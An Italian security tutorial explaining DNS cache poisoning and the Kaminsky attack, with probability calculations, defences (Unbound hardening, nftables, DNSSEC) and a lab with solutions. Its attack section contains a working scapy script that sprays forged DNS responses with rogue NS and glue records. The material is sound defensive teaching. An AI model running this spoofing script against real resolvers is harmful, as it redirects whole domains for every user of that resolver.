---
title: "DNS cache poisoning e attacco Kaminsky: avvelenare il resolver"
description: "Come un attaccante off-path indovina il TXID e la porta sorgente per avvelenare la cache di un resolver, perché l'attacco Kaminsky lo rende ripetibile, e come si difende con randomizzazione, DNS cookies, 0x20 e DNSSEC, con lab e soluzione."
slug: "dns-cache-poisoning-kaminsky"
date: 2026-12-22T09:00:00+02:00
lastmod: 2026-12-24T18:00:00+01:00
categories:
    - Security
    - Networking
tags:
    - Network Security
    - DNS Security
    - Attacks
    - Hardening
    - Linux
keywords:
    - DNS cache poisoning
    - Kaminsky
    - TXID
    - source port randomization
    - DNS cookies
    - 0x20
    - Unbound
image: "cover.png"
toc: true
math: true
links:
  - title: "RFC 5452 — Measures for Making DNS More Resilient against Forged Answers"
    description: "Le contromisure standard contro lo spoofing: porta casuale, TXID, 0x20 e validazione delle risposte."
    website: https://www.rfc-editor.org/rfc/rfc5452
  - title: "RFC 7873 — Domain Name System (DNS) Cookies"
    description: Meccanismo EDNS(0) di cookie client/server contro spoofing off-path.
    website: https://www.rfc-editor.org/rfc/rfc7873
  - title: "RFC 4033 — DNS Security Introduction and Requirements"
    description: Il modello DNSSEC che rende verificabile l'origine dei dati e non solo il trasporto.
    website: https://www.rfc-editor.org/rfc/rfc4033
---

## Perché conta

Un resolver ricorsivo risponde a centinaia o migliaia di client e **memorizza in cache** ciò che apprende. Se un attaccante riesce a far accettare una sola risposta falsa, ogni utente di quel resolver viene portato verso l'IP sbagliato per tutta la durata del TTL: phishing perfetto, intercettazione, malware via update. Non serve essere in mezzo al traffico: basta inviare pacchetti UDP con l'IP sorgente falsificato (*off-path*).

Nel 2008 Dan Kaminsky mostrò che l'attacco poteva essere ripetuto a volontà, senza aspettare la scadenza del TTL. È la ragione per cui oggi tutti i resolver randomizzano la porta sorgente, e per cui [DNSSEC e DoH]({{< relref "post/dns-security-dnssec-doh" >}}) non sono un lusso. Il tema si lega a [DNS rebinding]({{< relref "post/dns-rebinding-attacks" >}}) e [RPZ]({{< relref "post/dns-rpz-sinkholing" >}}), che invece lavorano su ciò che il resolver *già* risolve.

## Come funziona

Una risposta DNS su UDP viene accettata se corrispondono: IP e porta di destinazione (la porta sorgente della query), **TXID** a 16 bit, domanda e IP del server interrogato. L'unica «autenticazione» è quindi un segreto di circa $16 + 16 = 32$ bit.

```mermaid
sequenceDiagram
    participant A as Attaccante
    participant R as Resolver
    participant N as NS autoritativo (example.com)
    A->>R: query casuale-1234.example.com
    R->>N: query (TXID x, porta p)
    A-->>R: flood di risposte forgiate (TXID/porta ipotizzati)<br/>con NS e glue di example.com
    N->>R: risposta vera (troppo tardi?)
    R->>R: se una risposta falsa combacia: cache avvelenata
```

L'idea di Kaminsky: invece di chiedere `www.example.com` (che, se già in cache, non genera traffico), l'attaccante chiede nomi **inesistenti** (`a1.example.com`, `a2.example.com`, ...). Ogni query è una nuova gara, e la risposta falsa, oltre al nome, porta nella sezione *authority/additional* un record NS con glue verso un server dell'attaccante. Se vince, l'intero dominio finisce avvelenato, non un singolo nome.

La probabilità di vittoria dipende dallo spazio da indovinare. Con $k$ risposte forgiate per ogni gara e solo il TXID da indovinare ($2^{16}$ valori):

$$P(N) = 1-\left(1-\frac{k}{2^{16}}\right)^{N}$$

Con $k=100$ e $N=1000$ gare si ottiene $P \approx 78\%$, in pochi secondi. Con la porta casuale (circa $6\cdot 10^4$ porte utili) lo spazio sale a $\approx 4\cdot 10^9$ e, a parità di $k$ e $N$, $P \approx 2{,}4\cdot 10^{-5}$: servono milioni di gare, rilevabili e costose.

## L'attacco

Il laboratorio classico usa `scapy` contro un resolver di test (mai contro sistemi altrui). Una gara con TXID forzato si simula così:

```python
from scapy.all import *

target, ns = "10.0.0.2", "10.0.0.53"      # resolver, NS legittimo
qname = "a1234.example.com."
for txid in range(0, 65536, 655):          # k ~ 100 ipotesi
    pkt = (IP(src=ns, dst=target) /
           UDP(sport=53, dport=33333) /
           DNS(id=txid, qr=1, aa=1, qd=DNSQR(qname=qname),
               an=DNSRR(rrname=qname, rdata="192.0.2.66"),
               ns=DNSRR(rrname="example.com.", type="NS",
                        rdata="ns.evil.test."),
               ar=DNSRR(rrname="ns.evil.test.", rdata="192.0.2.66")))
    send(pkt, verbose=0)
```

Contro un resolver con porta fissa (`dport=33333`) funziona in secondi; contro uno moderno la porta cambia a ogni query e il flood diventa inutile. Per verificare lo stato di un resolver:

```bash
# la randomizzazione della porta e del TXID e' adeguata?
dig +short porttest.dns-oarc.net TXT
# osserva le query uscenti: le porte devono essere tutte diverse
tcpdump -ni eth0 'udp and dst port 53' -c 20
```

## La difesa

Le difese si sommano. La prima è **randomizzare la porta sorgente** e il TXID per ogni query (RFC 5452), con più socket e senza riuso. La seconda è la **randomizzazione del caso (0x20)**: il resolver scrive il nome con maiuscole/minuscole casuali, `eXaMpLe.cOm`, e il server autoritativo lo restituisce identico; una risposta forgiata «alla cieca» deve indovinare anche quel pattern, aggiungendo circa un bit per lettera. Terza, le **DNS cookies** (RFC 7873) legano la risposta a un cookie scambiato col server. Quarta, restringere gli ambienti: niente ricorsione aperta e **bailiwick checking** per scartare record fuori dalla zona.

```yaml {hl_lines=[3,4,5,8,9,10]}
# /etc/unbound/unbound.conf
server:
    use-caps-for-id: yes          # 0x20
    harden-glue: yes
    harden-referral-path: yes
    outgoing-port-avoid: "0-1023"
    outgoing-range: 4096          # tante porte sorgente
    unwanted-reply-threshold: 10000000   # difesa attiva: svuota la cache
    harden-dnssec-stripped: yes
    module-config: "validator iterator"
    auto-trust-anchor-file: "/var/lib/unbound/root.key"
```

La difesa definitiva resta **DNSSEC**: la risposta falsa non ha una firma valida, e il resolver validante la scarta indipendentemente da TXID e porta. Vanno poi chiusi i rimpalli: ricorsione solo per i client interni e rate limit.

```bash {hl_lines=[4,5]}
table inet filter {
  chain input {
    type filter hook input priority 0; policy accept;
    iifname "eth0" udp dport 53 ip saddr != 10.0.0.0/8 drop
    iifname "eth0" tcp dport 53 ip saddr != 10.0.0.0/8 drop
    iifname "eth0" ct state established,related accept
  }
}
```

Dal lato rilevazione conviene monitorare l'aumento di risposte con TXID non corrispondente (il contatore `unwanted replies` di Unbound) e, con un [IDS]({{< relref "post/ids-ips-suricata" >}}), picchi di risposte DNS da IP autoritativi che non hanno ricevuto query.

## Lab

In una rete isolata installa due resolver: uno vecchio con `query-source port 33333` e uno Unbound come sopra, più una VM attaccante con `scapy`.

1. Contro il resolver a porta fissa, con $k=100$, quante gare $N$ servono per $P \ge 50\%$?
2. Con porta randomizzata (circa 64.500 porte) e solo TXID+porta, quanto vale $P$ per $N=10^6$ e $k=100$?
3. Quale controllo di Unbound fa fallire una risposta con la sezione *additional* fuori dalla zona richiesta?
4. Perché DNSSEC protegge anche se TXID e porta vengono indovinati?

{{< rawhtml >}}
<details><summary>Soluzione</summary>
<p><strong>1.</strong> Si risolve $1-(1-100/65536)^N \ge 0{,}5$ da cui $N \ge \ln 0{,}5/\ln(1-0{,}001526) \approx 454$ gare.</p>
<p><strong>2.</strong> Lo spazio è $65536\cdot 64500 \approx 4{,}2\cdot 10^9$; per gara $p \approx 2{,}4\cdot 10^{-8}$, quindi $P \approx 1-e^{-N p} \approx 2{,}4\%$ per $N=10^6$. Con 0x20 attivo, lo spazio cresce ancora.</p>
<p><strong>3.</strong> <code>harden-glue: yes</code> e <code>harden-referral-path: yes</code> (bailiwick): i glue fuori dalla zona vengono ignorati.</p>
<p><strong>4.</strong> Perché la risposta deve essere <em>firmata</em> con la chiave della zona (catena di fiducia fino alla root): l'attaccante può indovinare il trasporto ma non produrre una RRSIG valida, e il resolver validante restituisce SERVFAIL.</p>
</details>
{{< /rawhtml >}}

## Conclusione

L'attacco Kaminsky ha dimostrato che 32 bit di segreto non bastano quando i tentativi sono gratuiti e ripetibili. Porta e TXID casuali, 0x20, cookie e controlli di bailiwick alzano il costo dell'attacco di molti ordini di grandezza; DNSSEC lo elimina alla radice, spostando la fiducia dal pacchetto alla firma. Il resolver va trattato come un'infrastruttura critica: chiuso agli esterni, validante e monitorato.

**Prossimo nella serie:** [DNS RPZ e sinkholing]({{< relref "post/dns-rpz-sinkholing" >}}) · [Torna alla roadmap]({{< relref "post/network-security-roadmap" >}})
